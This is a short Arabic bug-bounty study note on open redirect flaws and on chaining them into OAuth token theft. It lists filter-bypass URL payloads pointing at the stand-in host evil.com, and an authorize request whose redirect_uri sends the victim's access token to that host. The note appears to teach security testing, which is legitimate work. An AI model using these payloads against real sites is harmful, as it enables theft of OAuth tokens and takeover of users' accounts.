> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[08-client-side-vulnerabilities/README|💻 ثغرات جانب العميل]] / [[08-client-side-vulnerabilities/03-open-redirect-and-clickjacking/README|📁 03-open-redirect-and-clickjacking]]

---

# ↪️ إعادة التوجيه المفتوح وسرقة توكنات OAuth (Open Redirect to Account Takeover)

> **المرحلة**: 08.3 | **الخطورة**: Medium (مستقلة) / Critical (مع OAuth) | **متوسط المكافأة**: $500 - $5,000

---

## ⚡ تكنيكات تجاوز فلاتر الروابط:
- `//evil.com`
- `///evil.com`
- `https:evil.com`
- `https://target.com.evil.com`
- `https://target.com@evil.com`
- `https://target.com%252fevil.com`
- `https://target.com#@evil.com`

---

## 💥 الدمج القاتل مع OAuth (OAuth Token Theft):
إذا كان مزود خدمة الـ OAuth يتحقق من أن `redirect_uri` ينتمي لنطاق `target.com`:
```http
/oauth/authorize?client_id=123&redirect_uri=https://target.com/redirect?url=https://evil.com
```
يقبل مزود الخدمة الرابط لأنه يبدأ بـ `target.com`، ولكن السيرفر يعيد توجيه الضحية فوراً إلى `evil.com` حاملاً كود الـ OAuth السري في شريط العنوان (`#access_token=...`) ليسرقه المهاجم فوراً!
